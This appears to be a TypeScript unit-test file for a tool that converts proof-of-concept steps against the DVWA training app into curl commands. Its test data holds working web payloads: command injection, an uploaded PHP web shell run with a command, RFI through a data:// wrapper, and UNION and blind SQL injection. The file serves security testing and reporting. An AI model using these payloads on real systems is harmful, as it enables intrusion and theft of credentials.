import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { buildCurlFromPacket, convertStepsToCurl } from "./poc-curl.ts";

describe("convertStepsToCurl", () => {
  it("converts DVWA POST command injection with inline Cookie placeholder replaced by captured cookie", () => {
    const out = convertStepsToCurl(
      [
        {
          action:
            "POST /vulnerabilities/exec/ (Cookie: PHPSESSID=<admin session>, security=low) body: ip=127.0.0.1%3Bid&Submit=Submit",
          result: 'Response <pre>: "...uid=33(www-data)"',
        },
      ],
      {
        assetUrls: ["http://dvwa", "http://dvwa/vulnerabilities/exec/"],
        trafficReqHead: "POST /vulnerabilities/exec/ HTTP/1.1\nHost: dvwa\nCookie: PHPSESSID=real123; security=low\n",
      },
    );

    assert.equal(out.length, 1);
    assert.equal(out[0].converted, true);
    assert.equal(
      out[0].curl,
      "curl -i -X POST 'http://dvwa/vulnerabilities/exec/' -b 'PHPSESSID=real123; security=low' --data-raw 'ip=127.0.0.1%3Bid&Submit=Submit'",
    );
  });

  it("converts multipart upload primitive + follow-up RCE GET", () => {
    const out = convertStepsToCurl(
      [
        {
          action: 'POST /vulnerabilities/upload/ multipart uploaded=@iv14_cmd.php (<?php system($_GET["cmd"]); ?>)',
          result: '"<pre>../../hackable/uploads/iv14_cmd.php succesfully uploaded!</pre>"',
        },
        {
          action: "GET http://dvwa/hackable/uploads/iv14_cmd.php?cmd=id",
          result: 'HTTP 200 body: "uid=33(www-data)"',
        },
      ],
      {
        assetUrls: ["http://dvwa", "http://dvwa/vulnerabilities/upload/"],
      },
    );

    assert.equal(out[0].converted, true);
    assert.equal(
      out[0].curl,
      `curl -i -X POST 'http://dvwa/vulnerabilities/upload/' -F 'uploaded=@-;filename=iv14_cmd.php;type=application/x-php' <<< '<?php system($_GET["cmd"]); ?>'`,
    );
    assert.equal(out[1].converted, true);
    assert.equal(out[1].curl, "curl -i 'http://dvwa/hackable/uploads/iv14_cmd.php?cmd=id'");
  });

  it("resolves ellipsis endpoint and preconditions in RFI -> RCE chain", () => {
    const out = convertStepsToCurl(
      [
        {
          action:
            "RFI via data:// wrapper（PHP 8.4.28 上 allow_url_include 实际开启）：\nGET http://dvwa/vulnerabilities/fi/?page=data://text/plain;base64,PD9waHAgZWNobyAiUkZJX09LIjsgPz4=\npayload 为 <?php echo \"RFI_OK\"; ?>",
        },
        {
          action: "http wrapper 有效：\nGET .../?page=http://127.0.0.1:1/x.php",
        },
      ],
      {
        preconditions: ["Cookie: PHPSESSID=<valid>; security=low"],
        assetUrls: ["http://dvwa/vulnerabilities/fi/"],
      },
    );

    assert.equal(out[0].converted, true);
    assert.equal(
      out[0].curl,
      "curl -i 'http://dvwa/vulnerabilities/fi/?page=data://text/plain;base64,PD9waHAgZWNobyAiUkZJX09LIjsgPz4=' -b 'PHPSESSID=<valid>; security=low'",
    );
    assert.equal(out[1].converted, true);
    assert.equal(
      out[1].curl,
      "curl -i 'http://dvwa/vulnerabilities/fi/?page=http://127.0.0.1:1/x.php' -b 'PHPSESSID=<valid>; security=low'",
    );
  });

  it("handles pre-encoded SQLi URL without double-encoding %27 and converts shorthand params/UNION", () => {
    const out = convertStepsToCurl(
      [
        { action: "GET http://dvwa/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%2Cpassword+FROM+users--+-&Submit=Submit" },
        { action: "id=1'" },
        { action: "UNION database(),current_user()" },
      ],
      { assetUrls: ["http://dvwa/vulnerabilities/sqli/"] },
    );

    assert.equal(out[0].converted, true);
    assert.equal(
      out[0].curl,
      "curl -i 'http://dvwa/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%2Cpassword+FROM+users--+-&Submit=Submit'",
    );
    assert.equal(out[1].converted, true);
    assert.equal(
      out[1].curl,
      "curl -i -G 'http://dvwa/vulnerabilities/sqli/' --data-urlencode 'id=1'\\'''",
    );
    assert.equal(out[2].converted, true);
    assert.match(out[2].curl, /^curl -i -G 'http:\/\/dvwa\/vulnerabilities\/sqli\/' --data-urlencode /);
    assert.match(out[2].curl, /UNION SELECT database\(\),current_user\(\)/);
  });

  it("converts Blind SQLi queries containing spaces and quotes into safe -G --data-urlencode curls", () => {
    const out = convertStepsToCurl(
      [
        { action: "GET /vulnerabilities/sqli_blind/?id=1' AND '1'='1" },
        { action: "id=1' AND SLEEP(3)-- -" },
      ],
      { assetUrls: ["http://dvwa/vulnerabilities/sqli_blind/"] },
    );

    assert.equal(out[0].converted, true);
    assert.equal(
      out[0].curl,
      "curl -i -G 'http://dvwa/vulnerabilities/sqli_blind/' --data-urlencode 'id=1'\\'' AND '\\''1'\\''='\\''1'",
    );
    assert.equal(out[1].converted, true);
    assert.equal(
      out[1].curl,
      "curl -i -G 'http://dvwa/vulnerabilities/sqli_blind/' --data-urlencode 'id=1'\\'' AND SLEEP(3)-- -'",
    );
  });
});

describe("buildCurlFromPacket", () => {
  it("converts captured HTTP packet into curl skipping noisy headers", () => {
    const cmd = buildCurlFromPacket({
      method: "POST",
      url: "http://dvwa/vulnerabilities/exec/",
      reqHead:
        "POST /vulnerabilities/exec/ HTTP/1.1\r\nHost: dvwa\r\nContent-Length: 31\r\nCookie: PHPSESSID=abc; security=low\r\nContent-Type: application/x-www-form-urlencoded\r\n",
      reqBody: "ip=127.0.0.1%3Bid&Submit=Submit",
    });

    assert.equal(
      cmd,
      "curl -i -X POST 'http://dvwa/vulnerabilities/exec/' -b 'PHPSESSID=abc; security=low' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw 'ip=127.0.0.1%3Bid&Submit=Submit'",
    );
  });

  it("preserves exact CRLF boundaries on a single line for multipart packets", () => {
    const cmd = buildCurlFromPacket({
      method: "POST",
      url: "http://dvwa/vulnerabilities/upload/",
      reqHead: "POST /vulnerabilities/upload/ HTTP/1.1\r\nContent-Type: multipart/form-data; boundary=---b1\r\n",
      reqBody: "---b1\r\nContent-Disposition: form-data; name=\"uploaded\"; filename=\"cmd.php\"\r\n\r\n<?php system($_GET[\"cmd\"]); ?>\r\n---b1--\r\n",
    });

    assert.equal(cmd.includes("\n"), false);
    assert.equal(cmd.includes("\\r\\n"), true);
    assert.equal(cmd.includes("$_GET"), true);
  });
});
